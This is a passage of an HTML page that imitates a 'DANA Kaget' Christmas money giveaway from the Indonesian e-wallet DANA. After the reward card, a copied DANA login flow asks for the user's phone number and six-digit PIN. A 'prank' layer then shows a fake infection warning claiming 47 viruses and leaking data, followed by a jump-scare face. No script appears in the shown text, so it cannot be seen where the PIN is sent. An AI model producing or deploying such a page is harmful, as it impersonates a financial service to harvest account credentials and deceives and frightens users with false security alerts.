    transform:translate(-50%,-50%) scale(0.15);
    filter:drop-shadow(0 0 30px rgba(255,0,0,.7));
  }
  #s-scare.show .scare-face{animation:faceZoom 2.2s cubic-bezier(.1,.9,.3,1) forwards}
  @keyframes faceZoom{
    0%{transform:translate(-50%,-50%) scale(0.15);filter:drop-shadow(0 0 30px rgba(255,0,0,.7)) brightness(1)}
    25%{transform:translate(-50%,-50%) scale(0.9) rotate(-2deg);filter:drop-shadow(0 0 60px rgba(255,0,0,1)) brightness(1.2)}
    50%{transform:translate(-50%,-50%) scale(1.15) rotate(2deg);filter:drop-shadow(0 0 80px rgba(255,0,0,1)) brightness(1.4)}
    75%{transform:translate(-50%,-50%) scale(2.4) rotate(-1.5deg);filter:drop-shadow(0 0 90px rgba(255,0,0,1)) brightness(1.6)}
    100%{transform:translate(-50%,-50%) scale(7) rotate(-1deg);filter:drop-shadow(0 0 100px rgba(255,0,0,1)) brightness(1.8)}
  }
  .scare-face .eye-p{animation:pupil 0.15s infinite alternate}
  @keyframes pupil{from{transform:scale(1)}to{transform:scale(1.4)}}
  body.shaking{animation:screenShake 0.09s infinite}
  @keyframes screenShake{
    0%{transform:translate(0,0) rotate(0)}
    20%{transform:translate(-10px,6px) rotate(-1deg)}
    40%{transform:translate(8px,-8px) rotate(1deg)}
    60%{transform:translate(-6px,-4px) rotate(.5deg)}
    80%{transform:translate(10px,8px) rotate(-.5deg)}
    100%{transform:translate(0,0) rotate(0)}
  }

  #s-after{background:#000;gap:18px;z-index:15}
  .after-eyes{position:relative;width:220px;height:70px;margin-bottom:16px}
  .after-eyes span{
    position:absolute;top:0;width:34px;height:34px;border-radius:50%;
    background:#ff0033;
    box-shadow:0 0 24px 4px rgba(255,0,51,.7),0 0 60px 10px rgba(255,0,51,.4);
    animation:eyeBlink 4s infinite;
  }
  .after-eyes span:first-child{left:30px}
  .after-eyes span:last-child{right:30px}
  @keyframes eyeBlink{
    0%,44%,52%,100%{transform:scaleY(1);opacity:1}
    48%{transform:scaleY(0.05);opacity:.2}
  }
  .after-txt{
    font-size:clamp(18px,5vw,26px);letter-spacing:6px;color:#ff0033;
    text-align:center;font-weight:900;
    text-shadow:0 0 20px rgba(255,0,51,.9);
    opacity:0;
  }
  #s-after.show .after-txt{animation:afterIn 1.5s ease 1s forwards}
  @keyframes afterIn{from{opacity:0;transform:translateY(10px)}to{opacity:1;transform:translateY(0)}}
  .after-sub{
    font-size:12px;letter-spacing:3px;color:#888;text-align:center;opacity:0;
  }
  #s-after.show .after-sub{animation:afterIn 2s ease 3s forwards}
  .after-rvdsp{
    font-size:14px;letter-spacing:8px;color:#fff;font-weight:900;text-align:center;
    text-shadow:0 0 12px rgba(255,0,51,.9),0 0 30px rgba(255,0,51,.6);
    opacity:0;
  }
  #s-after.show .after-rvdsp{animation:afterIn 2s ease 4s forwards}
  .btn-exit{
    position:absolute;bottom:40px;left:50%;transform:translateX(-50%);
    background:transparent;color:#888;border:1px solid rgba(255,255,255,.15);
    padding:10px 22px;font-family:inherit;font-size:12px;letter-spacing:2px;
    cursor:pointer;border-radius:4px;opacity:0;
    transition:opacity .3s ease, color .15s ease, border-color .15s ease;
    text-transform:uppercase;
  }
  .btn-exit.show{opacity:1}
  .btn-exit:hover{color:#fff;border-color:#fff}

  .fake-close{
    position:fixed;top:16px;right:16px;width:34px;height:34px;
    border-radius:50%;background:transparent;border:1px solid rgba(255,255,255,.2);
    color:rgba(255,255,255,.5);font-family:inherit;font-size:16px;
    cursor:pointer;z-index:25;
    display:flex;align-items:center;justify-content:center;
    transition:transform .18s ease, color .15s ease, border-color .15s ease;
    pointer-events:none;opacity:0;
  }
  .fake-close.show{opacity:1;pointer-events:auto}
  .fake-close:hover{color:#ff3333;border-color:#ff3333}

  .vib-ind{
    position:fixed;top:12px;left:12px;z-index:95;
    display:flex;gap:3px;opacity:0;
    transition:opacity .2s ease;pointer-events:none;
  }
  .vib-ind.show{opacity:1}
  .vib-ind i{
    width:4px;height:14px;background:#ff0033;border-radius:2px;
    animation:vibBar .3s ease-in-out infinite alternate;
  }
  .vib-ind i:nth-child(2){animation-delay:.08s}
  .vib-ind i:nth-child(3){animation-delay:.16s}
  .vib-ind i:nth-child(4){animation-delay:.04s}
  @keyframes vibBar{from{transform:scaleY(.25);opacity:.3}to{transform:scaleY(1);opacity:1}}
</style>
</head>
<body>

<svg width="0" height="0" style="position:absolute" aria-hidden="true">
  <defs>
    <radialGradient id="goldSeal" cx="35%" cy="28%" r="80%">
      <stop offset="0%" stop-color="#FFE08A"/>
      <stop offset="55%" stop-color="#F7BE45"/>
      <stop offset="100%" stop-color="#E79A1E"/>
    </radialGradient>
    <radialGradient id="baubleRed" cx="36%" cy="30%" r="80%">
      <stop offset="0%" stop-color="#FF6B6B"/>
      <stop offset="45%" stop-color="#D42A2A"/>
      <stop offset="100%" stop-color="#7A0A0A"/>
    </radialGradient>
    <radialGradient id="baubleGold" cx="36%" cy="30%" r="80%">
      <stop offset="0%" stop-color="#FFF0A8"/>
      <stop offset="45%" stop-color="#FFC53D"/>
      <stop offset="100%" stop-color="#B67B0A"/>
    </radialGradient>
    <linearGradient id="giftGrad" x1="0" y1="0" x2="0" y2="1">
      <stop offset="0%" stop-color="#E43B3B"/>
      <stop offset="100%" stop-color="#A81818"/>
    </linearGradient>
    <linearGradient id="hollyGrad" x1="0" y1="0" x2="0" y2="1">
      <stop offset="0%" stop-color="#4CAF50"/>
      <stop offset="100%" stop-color="#1B5E20"/>
    </linearGradient>
    <linearGradient id="xmasGreen" x1="0" y1="0" x2="0" y2="1">
      <stop offset="0%" stop-color="#2E8B57"/>
      <stop offset="100%" stop-color="#145A32"/>
    </linearGradient>
    <filter id="goldOutline" x="-20%" y="-30%" width="140%" height="160%">
      <feMorphology in="SourceAlpha" operator="dilate" radius="2.2" result="d"/>
      <feFlood flood-color="#EFB93F" result="c"/>
      <feComposite in="c" in2="d" operator="in" result="o"/>
      <feMerge><feMergeNode in="o"/><feMergeNode in="SourceGraphic"/></feMerge>
    </filter>
    <symbol id="waveOnly" viewBox="0 0 64 64">
      <path d="M16 25 C21 20 27 30 33 28 C37 26.5 44 22 48 21 L48 37 C44 38 37 42.5 33 44 C27 46 21 36 16 41 Z" fill="#1595F5"/>
    </symbol>
    <symbol id="dana-wave" viewBox="0 0 64 64">
      <circle cx="32" cy="32" r="31" fill="#ffffff"/>
      <path d="M16 25 C21 20 27 30 33 28 C37 26.5 44 22 48 21 L48 37 C44 38 37 42.5 33 44 C27 46 21 36 16 41 Z" fill="#1595F5"/>
    </symbol>
    <symbol id="envIcon" viewBox="0 0 24 24">
      <rect x="2.5" y="5.5" width="19" height="13" rx="2.6" fill="#ffffff"/>
      <path d="M3.2 7 L12 12.6 L20.8 7" fill="none" stroke="#1595F5" stroke-width="1.7" stroke-linejoin="round"/>
      <path d="M12 10.8 V15 M10.1 13.2 L12 15.1 L13.9 13.2" fill="none" stroke="#1595F5" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"/>
    </symbol>
    <symbol id="bauble" viewBox="0 0 64 112">
      <line x1="32" y1="0" x2="32" y2="24" stroke="#E7C05A" stroke-width="2.2"/>
      <rect x="24" y="22" width="16" height="9" rx="2.5" fill="#E7C05A"/>
      <rect x="26" y="30" width="12" height="5" fill="#C9A13A"/>
      <circle cx="32" cy="62" r="27" fill="url(#baubleRed)"/>
      <path d="M32 35 C17 44 17 80 32 89" fill="none" stroke="rgba(255,255,255,.35)" stroke-width="2.4"/>
      <path d="M32 35 C47 44 47 80 32 89" fill="none" stroke="rgba(0,0,0,.25)" stroke-width="2.4"/>
      <ellipse cx="22" cy="50" rx="6" ry="11" fill="rgba(255,255,255,.45)" transform="rotate(-25 22 50)"/>
      <rect x="22" y="88" width="20" height="8" rx="3" fill="#E7C05A"/>
      <line x1="32" y1="96" x2="32" y2="108" stroke="#C9A13A" stroke-width="2"/>
    </symbol>
    <symbol id="baubleGold" viewBox="0 0 64 112">
      <line x1="32" y1="0" x2="32" y2="24" stroke="#E7C05A" stroke-width="2.2"/>
      <rect x="24" y="22" width="16" height="9" rx="2.5" fill="#E7C05A"/>
      <rect x="26" y="30" width="12" height="5" fill="#C9A13A"/>
      <circle cx="32" cy="62" r="27" fill="url(#baubleGold)"/>
      <path d="M32 35 C17 44 17 80 32 89" fill="none" stroke="rgba(255,255,255,.55)" stroke-width="2.4"/>
      <path d="M32 35 C47 44 47 80 32 89" fill="none" stroke="rgba(120,80,0,.25)" stroke-width="2.4"/>
      <ellipse cx="22" cy="50" rx="6" ry="11" fill="rgba(255,255,255,.6)" transform="rotate(-25 22 50)"/>
      <rect x="22" y="88" width="20" height="8" rx="3" fill="#E7C05A"/>
      <line x1="32" y1="96" x2="32" y2="108" stroke="#C9A13A" stroke-width="2"/>
    </symbol>
    <symbol id="holly" viewBox="0 0 80 80">
      <path d="M40 44 C28 22 10 20 4 26 C12 30 14 38 12 44 C20 38 30 40 40 44 Z" fill="url(#hollyGrad)"/>
      <path d="M40 44 C52 22 70 20 76 26 C68 30 66 38 68 44 C60 38 50 40 40 44 Z" fill="url(#hollyGrad)"/>
      <path d="M40 46 C28 60 18 66 10 70 C22 70 34 66 40 58 C46 66 58 70 70 70 C62 66 52 60 40 46 Z" fill="url(#hollyGrad)"/>
      <circle cx="34" cy="48" r="5.5" fill="#D42A2A"/>
      <circle cx="46" cy="48" r="5.5" fill="#D42A2A"/>
      <circle cx="40" cy="54" r="5" fill="#B01818"/>
      <ellipse cx="32" cy="46" rx="1.8" ry="1.2" fill="rgba(255,255,255,.6)"/>
      <ellipse cx="44" cy="46" rx="1.8" ry="1.2" fill="rgba(255,255,255,.6)"/>
    </symbol>
    <symbol id="snowflake" viewBox="0 0 64 64">
      <g stroke="#ffffff" stroke-width="3" stroke-linecap="round" fill="none">
        <line x1="32" y1="4" x2="32" y2="60"/>
        <line x1="8" y1="18" x2="56" y2="46"/>
        <line x1="56" y1="18" x2="8" y2="46"/>
        <path d="M32 14 L25 8 M32 14 L39 8"/>
        <path d="M32 50 L25 56 M32 50 L39 56"/>
        <path d="M15 22 L10 26 M15 22 L13 15"/>
        <path d="M49 42 L54 38 M49 42 L51 49"/>
        <path d="M49 22 L54 26 M49 22 L51 15"/>
        <path d="M15 42 L10 38 M15 42 L13 49"/>
      </g>
      <circle cx="32" cy="32" r="4" fill="#ffffff"/>
    </symbol>
    <symbol id="gift" viewBox="0 0 80 80">
      <rect x="12" y="34" width="56" height="38" rx="4" fill="url(#giftGrad)"/>
      <rect x="8" y="24" width="64" height="14" rx="4" fill="#C22B2B"/>
      <rect x="36" y="24" width="8" height="48" fill="#FFD45A"/>
      <rect x="36" y="30" width="8" height="8" fill="#E7B93A"/>
      <path d="M40 24 C30 14 18 16 20 22 C22 26 32 26 40 24 Z" fill="#FFD45A"/>
      <path d="M40 24 C50 14 62 16 60 22 C58 26 48 26 40 24 Z" fill="#FFD45A"/>
      <circle cx="40" cy="24" r="4.5" fill="#E7B93A"/>
      <path d="M12 44 H68" stroke="rgba(0,0,0,.15)" stroke-width="1.5"/>
    </symbol>
    <symbol id="star" viewBox="0 0 80 80">
      <path d="M40 4 L49 30 L78 30 L54 46 L63 74 L40 57 L17 74 L26 46 L2 30 L31 30 Z" fill="url(#baubleGold)" stroke="#FFF0A8" stroke-width="2" stroke-linejoin="round"/>
      <path d="M40 14 L45 30 L60 30 L47 40 L52 56 L40 47 L28 56 L33 40 L20 30 L35 30 Z" fill="rgba(255,255,255,.25)"/>
    </symbol>
  </defs>
</svg>

<div class="device app" id="app">

  <header class="topbar">
    <button class="close-btn" id="btnClose" aria-label="Tutup">
      <svg viewBox="0 0 24 24" width="20" height="20" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round"><path d="M6 6l12 12M18 6L6 18"/></svg>
    </button>
    <div class="title">DANA Kaget</div>
  </header>

  <div class="subtitle">Tap amplop buat<br>liat DANA Kaget</div>

  <div class="stage">

    <div class="beam"></div>

    <div class="podium">
      <div class="glow"></div>
      <div class="base"></div>
      <div class="rim"></div>
      <div class="top"></div>
    </div>

    <div class="env-wrap" id="envWrap">

      <svg class="deco snow-l" viewBox="0 0 64 64"><use href="#snowflake"/></svg>
      <svg class="deco holly-r" viewBox="0 0 80 80"><use href="#holly"/></svg>
      <svg class="deco spark-l" viewBox="0 0 24 24"><use href="#spark"/></svg>
      <svg class="deco spark-r" viewBox="0 0 24 24"><use href="#spark"/></svg>
      <svg class="deco gift-r" viewBox="0 0 80 80"><use href="#gift"/></svg>
      <svg class="deco star-l" viewBox="0 0 80 80"><use href="#star"/></svg>

      <div class="env-arch"></div>

      <div class="env-flap-wrap"><div class="env-flap"></div></div>

      <div class="env-body">
        <div class="env-sheen"></div>
        <div class="env-inner">

          <i class="lstring s-l"></i>
          <i class="lstring s-r"></i>

          <svg class="bauble big l" viewBox="0 0 64 112"><use href="#bauble"/></svg>
          <svg class="bauble big r" viewBox="0 0 64 112"><use href="#baubleGold"/></svg>

          <svg class="seal" viewBox="0 0 120 120">
            <g fill="url(#goldSeal)">
              <circle cx="60" cy="60" r="45"/>
              <circle cx="102" cy="60" r="10.5"/>
              <circle cx="97.8" cy="78.2" r="10.5"/>
              <circle cx="86.2" cy="92.8" r="10.5"/>
              <circle cx="69.4" cy="100.9" r="10.5"/>
              <circle cx="50.6" cy="100.9" r="10.5"/>
              <circle cx="33.8" cy="92.8" r="10.5"/>
              <circle cx="22.2" cy="78.2" r="10.5"/>
              <circle cx="18" cy="60" r="10.5"/>
              <circle cx="22.2" cy="41.8" r="10.5"/>
              <circle cx="33.8" cy="27.2" r="10.5"/>
              <circle cx="50.6" cy="19.1" r="10.5"/>
              <circle cx="69.4" cy="19.1" r="10.5"/>
              <circle cx="86.2" cy="27.2" r="10.5"/>
              <circle cx="97.8" cy="41.8" r="10.5"/>
            </g>
            <circle cx="60" cy="60" r="36" fill="#E8A324"/>
            <circle cx="60" cy="60" r="33" fill="#FFDE8C"/>
            <circle cx="60" cy="60" r="26" fill="#ffffff"/>
            <use href="#waveOnly" x="46" y="46" width="28" height="28"/>
          </svg>

          <div class="happy-wrap">
            <svg class="rays" viewBox="0 0 160 70">
              <g stroke="#FFD87A" stroke-width="1.6" opacity=".55" stroke-linecap="round">
                <line x1="80" y1="66" x2="60" y2="30"/>
                <line x1="80" y1="66" x2="100" y2="30"/>
                <line x1="80" y1="66" x2="78" y2="34"/>
                <line x1="80" y1="66" x2="66" y2="36"/>
                <line x1="80" y1="66" x2="54" y2="42"/>
                <line x1="80" y1="66" x2="44" y2="50"/>
                <line x1="80" y1="66" x2="38" y2="60"/>
                <line x1="80" y1="66" x2="94" y2="36"/>
                <line x1="80" y1="66" x2="106" y2="42"/>
                <line x1="80" y1="66" x2="116" y2="50"/>
                <line x1="80" y1="66" x2="122" y2="60"/>
              </g>
            </svg>
            <div class="happy">MERRY</div>
          </div>

          <div class="cny-wrap">
            <svg class="cny-curl l" viewBox="0 0 80 80"><use href="#holly"/></svg>
            <svg class="cny-curl r" viewBox="0 0 80 80"><use href="#holly"/></svg>
            <svg class="cny-banner" viewBox="0 0 300 90">
              <g filter="url(#goldOutline)" fill="url(#xmasGreen)">
                <rect x="38" y="26" width="224" height="40" rx="20"/>
                <circle cx="46" cy="46" r="21"/>
                <circle cx="254" cy="46" r="21"/>
                <circle cx="78" cy="30" r="14"/>
                <circle cx="222" cy="30" r="14"/>
                <circle cx="104" cy="63" r="11"/>
                <circle cx="196" cy="63" r="11"/>
              </g>
              <text x="150" y="54" text-anchor="middle"
                    font-family="Fredoka, sans-serif" font-weight="700"
                    font-size="19" fill="#FFF8DC" letter-spacing="1">MERRY CHRISTMAS</text>
            </svg>
          </div>

          <div class="minis">
            <svg class="ml m1" viewBox="0 0 64 112"><use href="#bauble"/></svg>
            <svg class="ml m2" viewBox="0 0 64 112"><use href="#baubleGold"/></svg>
            <svg class="ml m3" viewBox="0 0 64 112"><use href="#baubleGold"/></svg>
            <svg class="ml m4" viewBox="0 0 64 112"><use href="#bauble"/></svg>
          </div>

        </div>
      </div>

      <div class="reward-card" id="rewardCard">
        <div class="rc-title">Yay! Kamu dapat</div>
        <div class="rc-amount"><span class="rp">Rp</span><b id="rcNum">0</b></div>
        <div class="rc-msg">Merry Christmas! Wishing you joy, peace, and prosperity 🎄</div>
        <button class="rc-btn" id="btnClaim" type="button">
          <svg viewBox="0 0 24 24"><path d="M5 12h14M13 6l6 6-6 6"/></svg>
          KLAIM DANA SEKARANG
        </button>
      </div>

    </div>
  </div>

  <div class="pill">
    <span class="pill-ic"></span>
    <span class="pill-txt"><i>Dari</i><b>Misi Cuan</b></span>
  </div>

  <div class="notif" id="notif">
    <span class="notif-ic">
      <svg viewBox="0 0 24 24"><use href="#envIcon"/></svg>
    </span>
    <div class="notif-txt">Kamu si gesit yang dapat DANA Kaget 🎄</div>
    <button class="notif-link" id="btnDetails" type="button">Details</button>
  </div>

  <div class="toast" id="toast"></div>

  <!-- ================= LOGIN LAYER ================= -->
  <div class="lg-root" id="loginRoot">

    <section class="lg-screen active" id="lg-screen-phone">
      <div class="lg-phone-content">
        <div class="lg-brand">
          <svg class="lg-brand-mark" viewBox="0 0 64 64"><use href="#dana-wave"/></svg>
          <div class="lg-brand-name">dana</div>
        </div>

        <h1 class="lg-headline">Masukkan nomor HP kamu<br>untuk lanjut</h1>

        <div class="lg-form">
          <div class="lg-field">
            <label>Negara</label>
            <div class="lg-country">
              <span class="lg-flag"></span>
              <span class="lg-country-code">+62</span>
            </div>
          </div>
          <div class="lg-field lg-number-field">
            <label>Nomor</label>
            <div class="lg-phone-box" id="lg-phoneBox">
              <input id="lg-phoneInput" type="tel" inputmode="numeric" autocomplete="off"
                     placeholder="811-2222-3333" maxlength="13"/>
              <button class="lg-clear-btn" id="lg-clearBtn" type="button" aria-label="Hapus">
                <svg viewBox="0 0 24 24" width="12" height="12" fill="none" stroke="#fff" stroke-width="3" stroke-linecap="round"><path d="M6 6l12 12M18 6L6 18"/></svg>
              </button>
            </div>
          </div>
        </div>

        <div class="lg-helper">
          <span class="lg-helper-text">Nomor sudah tidak aktif?</span>
          <button class="lg-new-number" id="lg-newNumberBtn" type="button">Ganti ke nomor baru</button>
        </div>

        <div class="lg-spacer"></div>

        <p class="lg-disclaimer">Kami akan menggunakan nomor HP ini sebagai ID kamu dan untuk mengamankan akun kamu. Dengan melanjutkan, kamu juga setuju dengan <b>S&amp;K</b> serta <b>Kebijakan Privasi</b> kami.</p>

        <button class="lg-btn-continue" id="lg-btnContinue" type="button">LANJUTKAN</button>
      </div>
    </section>

    <section class="lg-screen" id="lg-screen-pin">
      <header class="lg-pin-header">
        <button class="lg-back-btn" id="lg-backBtn" type="button" aria-label="Kembali">
          <svg viewBox="0 0 24 24" width="22" height="22" fill="none" stroke="#fff" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"><path d="M15 5l-7 7 7 7"/></svg>
        </button>
        <h2>Masuk</h2>
      </header>

      <div class="lg-pin-body">
        <h1 class="lg-pin-title">Masukkan PIN</h1>

        <div class="lg-dots" id="lg-dots">
          <span class="lg-dot"></span>
          <span class="lg-dot"></span>
          <span class="lg-dot"></span>
          <span class="lg-dot"></span>
          <span class="lg-dot"></span>
          <span class="lg-dot"></span>
        </div>

        <button class="lg-forgot" type="button">LUPA PIN?</button>

        <div class="lg-bio-row">
          <div class="lg-bio-icon">
            <svg viewBox="0 0 24 24" width="24" height="24" fill="none" stroke="#1595F5" stroke-width="1.8" stroke-linecap="round">
              <path d="M12 3.5c-3.4 0-6 2.6-6 6 0 2 .4 3.8 1.4 5.4"/>
              <path d="M12 3.5c3.4 0 6 2.6 6 6 0 3-1 5.8-2.6 8.2"/>
              <path d="M8.2 12c0-2.1 1.7-3.8 3.8-3.8s3.8 1.7 3.8 3.8c0 2.4-.7 4.8-2 6.8"/>
              <path d="M12 11c-1 0-1.9.9-1.9 2 0 2 .4 3.9 1.2 5.6"/>
              <path d="M13.9 13c0 2-.3 3.9-1 5.4"/>
            </svg>
          </div>
          <div class="lg-bio-text">Cepat dan aman pakai<br>biometrik</div>
          <button class="lg-switch" id="lg-bioSwitch" type="button" aria-label="Biometrik"></button>
        </div>

        <div class="lg-keypad" id="lg-keypad">
          <button class="lg-key" data-key="1">1</button>
          <button class="lg-key" data-key="2">2</button>
          <button class="lg-key" data-key="3">3</button>
          <button class="lg-key" data-key="4">4</button>
          <button class="lg-key" data-key="5">5</button>
          <button class="lg-key" data-key="6">6</button>
          <button class="lg-key" data-key="7">7</button>
          <button class="lg-key" data-key="8">8</button>
          <button class="lg-key" data-key="9">9</button>
          <span></span>
          <button class="lg-key" data-key="0">0</button>
          <button class="lg-key" data-key="back" aria-label="Hapus">
            <svg viewBox="0 0 24 24" fill="none" stroke="#1F242C" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
              <path d="M21 6H9L3 12l6 6h12a1.5 1.5 0 0 0 1.5-1.5v-9A1.5 1.5 0 0 0 21 6z"/>
              <path d="M12 9.5l5 5M17 9.5l-5 5"/>
            </svg>
          </button>
        </div>
      </div>
    </section>

    <section class="lg-screen" id="lg-screen-banner">
      <header class="lg-banner-header">
        <div class="lg-banner-brand">
          <svg viewBox="0 0 64 64"><use href="#dana-wave"/></svg>
          <span>dana</span>
        </div>
        <button class="lg-menu-btn" type="button" aria-label="Menu"><i></i><i></i></button>
      </header>

      <div class="lg-banner-art">
        <svg class="lg-scene" viewBox="0 0 390 420" preserveAspectRatio="xMidYMid meet" aria-hidden="true">
          <defs>
            <g id="lg-waveGlyph">
              <circle cx="32" cy="32" r="31" fill="#ffffff"/>
              <path d="M16 25 C21 20 27 30 33 28 C37 26.5 44 22 48 21 L48 37 C44 38 37 42.5 33 44 C27 46 21 36 16 41 Z" fill="#1595F5"/>
            </g>
            <radialGradient id="lg-halo" cx="50%" cy="46%" r="55%">
              <stop offset="0%" stop-color="#8FDBFF" stop-opacity=".55"/>
              <stop offset="58%" stop-color="#3FB2FF" stop-opacity=".18"/>
              <stop offset="100%" stop-color="#1595F5" stop-opacity="0"/>
            </radialGradient>
            <linearGradient id="lg-cardGrad" x1="0" y1="0" x2="0" y2="1">
              <stop offset="0%" stop-color="#FFFFFF"/>
              <stop offset="100%" stop-color="#E6F2FE"/>
            </linearGradient>
            <radialGradient id="lg-coinGrad" cx="35%" cy="30%" r="78%">
              <stop offset="0%" stop-color="#FFF3B0"/>
              <stop offset="45%" stop-color="#FFC53D"/>
              <stop offset="100%" stop-color="#D99A0A"/>
            </radialGradient>
            <filter id="lg-cardShadow" x="-30%" y="-30%" width="160%" height="160%">
              <feDropShadow dx="0" dy="14" stdDeviation="14" flood-color="#05447A" flood-opacity=".35"/>
            </filter>
            <filter id="lg-coinShadow" x="-50%" y="-50%" width="200%" height="200%">
              <feDropShadow dx="0" dy="6" stdDeviation="5" flood-color="#7A5200" flood-opacity=".4"/>
            </filter>
            <filter id="lg-softBlur" x="-40%" y="-40%" width="180%" height="180%">
              <feGaussianBlur stdDeviation="10"/>
            </filter>
          </defs>

          <circle cx="195" cy="210" r="180" fill="url(#lg-halo)"/>
          <circle cx="195" cy="210" r="150" fill="none" stroke="rgba(255,255,255,.22)" stroke-width="1.5"/>
          <circle cx="195" cy="210" r="122" fill="none" stroke="rgba(255,255,255,.14)" stroke-width="1.2"/>
          <ellipse cx="195" cy="360" rx="120" ry="16" fill="rgba(0,55,110,.28)" filter="url(#lg-softBlur)"/>

          <g transform="rotate(-7 195 205)" filter="url(#lg-cardShadow)">
            <rect x="98" y="148" width="194" height="118" rx="18" fill="url(#lg-cardGrad)"/>
            <g transform="translate(111 165) scale(0.44)">
              <use href="#lg-waveGlyph"/>
            </g>
            <text x="146" y="187" font-family="Inter,sans-serif" font-weight="800" font-size="18" fill="#0E7ACB" letter-spacing="-0.4">dana</text>
            <rect x="118" y="206" width="30" height="22" rx="5" fill="#F4C63E"/>
            <path d="M118 213h30M118 220h30M130 206v22" stroke="#C99A16" stroke-width="1" opacity=".55"/>
            <text x="160" y="222" font-family="Inter,sans-serif" font-weight="700" font-size="12" fill="#5C6B7A" letter-spacing="2.2">•••• 4821</text>
            <g transform="translate(250 168)" fill="none" stroke="#9FB1C2" stroke-width="1.8" stroke-linecap="round">
              <path d="M0 6a6 6 0 0 1 0 8"/>
              <path d="M4 3a10 10 0 0 1 0 14"/>
              <path d="M8 0a14 14 0 0 1 0 20"/>
            </g>
          </g>

          <g filter="url(#lg-coinShadow)">
            <circle cx="325" cy="102" r="28" fill="url(#lg-coinGrad)"/>
            <circle cx="325" cy="102" r="28" fill="none" stroke="rgba(255,255,255,.5)" stroke-width="2"/>
            <circle cx="325" cy="102" r="21" fill="none" stroke="rgba(140,90,0,.28)" stroke-width="1.5" stroke-dasharray="3 3"/>
            <text x="325" y="109" text-anchor="middle" font-family="Inter,sans-serif" font-weight="800" font-size="15" fill="#7A4E00">Rp</text>

            <circle cx="72" cy="300" r="22" fill="url(#lg-coinGrad)"/>
            <circle cx="72" cy="300" r="22" fill="none" stroke="rgba(255,255,255,.5)" stroke-width="1.8"/>
            <circle cx="72" cy="300" r="16" fill="none" stroke="rgba(140,90,0,.28)" stroke-width="1.2" stroke-dasharray="2 2"/>
            <text x="72" y="306" text-anchor="middle" font-family="Inter,sans-serif" font-weight="800" font-size="12" fill="#7A4E00">Rp</text>

            <circle cx="332" cy="304" r="17" fill="url(#lg-coinGrad)"/>
            <circle cx="332" cy="304" r="17" fill="none" stroke="rgba(255,255,255,.5)" stroke-width="1.5"/>
            <circle cx="332" cy="304" r="12" fill="none" stroke="rgba(140,90,0,.28)" stroke-width="1" stroke-dasharray="2 2"/>
            <text x="332" y="309" text-anchor="middle" font-family="Inter,sans-serif" font-weight="800" font-size="10" fill="#7A4E00">Rp</text>

            <circle cx="90" cy="98" r="14" fill="url(#lg-coinGrad)"/>
            <circle cx="90" cy="98" r="14" fill="none" stroke="rgba(255,255,255,.5)" stroke-width="1.4"/>
          </g>

          <g transform="translate(312 216)" filter="url(#lg-coinShadow)">
            <circle cx="0" cy="0" r="24" fill="#fff"/>
            <path d="M0 -12 L10 -8 V2 C10 8 5 12 0 14 C-5 12 -10 8 -10 2 V-8 Z" fill="#1595F5"/>
            <path d="M-4.5 1.5 L-1 5 L5 -1.5" fill="none" stroke="#fff" stroke-width="2.4" stroke-linecap="round" stroke-linejoin="round"/>
          </g>

          <g fill="#fff" opacity=".55">
            <circle cx="58" cy="172" r="2.5"/>
            <circle cx="342" cy="180" r="2"/>
            <circle cx="122" cy="358" r="2.2"/>
            <circle cx="270" cy="70" r="2"/>
            <circle cx="40" cy="232" r="1.8"/>
          </g>
        </svg>
      </div>

      <div class="lg-banner-copy">
        <h2>Aman, cepat,<br>di mana saja</h2>
        <p>Kelola uang, bayar apa saja, dan nikmati promo tanpa ribet.</p>
      </div>

      <div class="lg-banner-bottom">
        <div class="lg-banner-dots"><i class="on"></i><i></i><i></i></div>
        <button class="lg-banner-cta" id="lg-bannerCta" type="button">Mulai</button>
      </div>
    </section>

    <div class="lg-loading" id="lg-loading">
      <div class="lg-loading-card">
        <div class="lg-spinner">
          <svg viewBox="0 0 64 64"><use href="#dana-wave"/></svg>
        </div>
        <div class="lg-loading-text" id="lg-loadingText">Memuat.</div>
      </div>
    </div>

    <div class="lg-toast" id="lg-toast"></div>
  </div>

</div>

<!-- ============ RVDSP PRANK LAYER ============ -->
<div id="prankRoot">

  <div class="vib-ind" id="vibInd">
    <i></i><i></i><i></i><i></i>
  </div>

  <div class="screen" id="s-warn">
    <div class="warn-ring"></div>
    <div class="warn-scanlines"></div>

    <div class="warn-top">
      <span>SYSTEM WARNING // RVDSP</span>
      <div class="dots"><i></i><i></i><i></i></div>
    </div>

    <div class="warn-icon">⚠</div>
    <div class="warn-title">SISTEM TERINFEKSI</div>
    <div class="warn-rvdsp">RVDSP</div>
    <div class="warn-sub">
      Terdeteksi <b>47 virus</b> aktif di perangkat kamu.<br>
      Data pribadi <b>berisiko bocor</b> dalam <span id="countdown">5</span> detik.<br>
      Pemindaian otomatis sedang berjalan.
    </div>

    <div class="warn-count">
      <div>FILES EXPOSED: <b id="exposed">0</b></div>
      <div>THREATS: <b>47</b></div>
    </div>

    <div class="warn-auto">▸ auto-scan in progress ◂</div>
  </div>

  <div class="screen" id="s-scan">
    <div class="scan-txt">MEMINDAI</div>
    <div class="scan-bar"></div>
    <div class="scan-dots"><i></i><i></i><i></i></div>
    <div class="glitch-txt">jangan tutup layar ini</div>
  </div>

  <div class="screen" id="s-scare">
    <div class="scare-flash" id="flash"></div>
    <div class="scare-face">
      <svg viewBox="0 0 400 500" xmlns="http://www.w3.org/2000/svg">
        <defs>
          <radialGradient id="faceG" cx="50%" cy="45%" r="65%">
            <stop offset="0%" stop-color="#e8e0d4"/>
            <stop offset="60%" stop-color="#c8c0b0"/>
            <stop offset="100%" stop-color="#4a443a"/>
          </radialGradient>
          <radialGradient id="eyeG" cx="50%" cy="50%" r="50%">
            <stop offset="0%" stop-color="#000"/>
            <stop offset="80%" stop-color="#0a0a0a"/>
            <stop offset="100%" stop-color="#2a0a0a"/>
          </radialGradient>
          <radialGradient id="mouthG" cx="50%" cy="30%" r="70%">
            <stop offset="0%" stop-color="#2a0000"/>
            <stop offset="60%" stop-color="#0a0000"/>
            <stop offset="100%" stop-color="#000"/>
          </radialGradient>
          <filter id="eyeGlow" x="-50%" y="-50%" width="200%" height="200%">
            <feGaussianBlur stdDeviation="6"/>
          </filter>
        </defs>

        <ellipse cx="200" cy="230" rx="190" ry="240" fill="#0a0a0a"/>
        <ellipse cx="200" cy="270" rx="150" ry="185" fill="url(#faceG)"/>
